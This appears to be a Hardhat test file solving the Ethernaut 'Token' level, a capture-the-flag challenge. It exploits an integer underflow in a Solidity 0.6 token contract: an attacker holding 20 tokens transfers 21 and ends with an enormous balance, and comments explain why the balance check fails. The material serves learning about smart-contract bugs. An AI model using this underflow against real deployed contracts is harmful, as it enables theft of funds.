const { expect } = require("chai");
const { ethers } = require("hardhat");

describe("Level 5 - Token", function () {
  let token;
  let deployer, attacker, other;
  const INITIAL_SUPPLY = 21000000; // 21 million like bitcoin heh

  beforeEach(async function () {
    [deployer, attacker, other] = await ethers.getSigners();
    const Token = await ethers.getContractFactory("Token");
    token = await Token.deploy(INITIAL_SUPPLY);
    await token.deployed();

    // give the attacker 20 tokens (like the real ethernaut level)
    await token.connect(deployer).transfer(attacker.address, 20);
  });

  it("should underflow balance by transferring more than you have", async function () {
    // attacker has 20 tokens. transfer 21 to someone else.
    // in solidity 0.6 this underflows: 20 - 21 = 2^256 - 1
    // the require(balances[msg.sender] - _value >= 0) is useless because
    // uint can never be negative, the subtraction just wraps around
    await token.connect(attacker).transfer(other.address, 21);

    const attackerBal = await token.balanceOf(attacker.address);
    // should be a ridiculously huge number
    expect(attackerBal).to.be.gt(INITIAL_SUPPLY);
  });
});
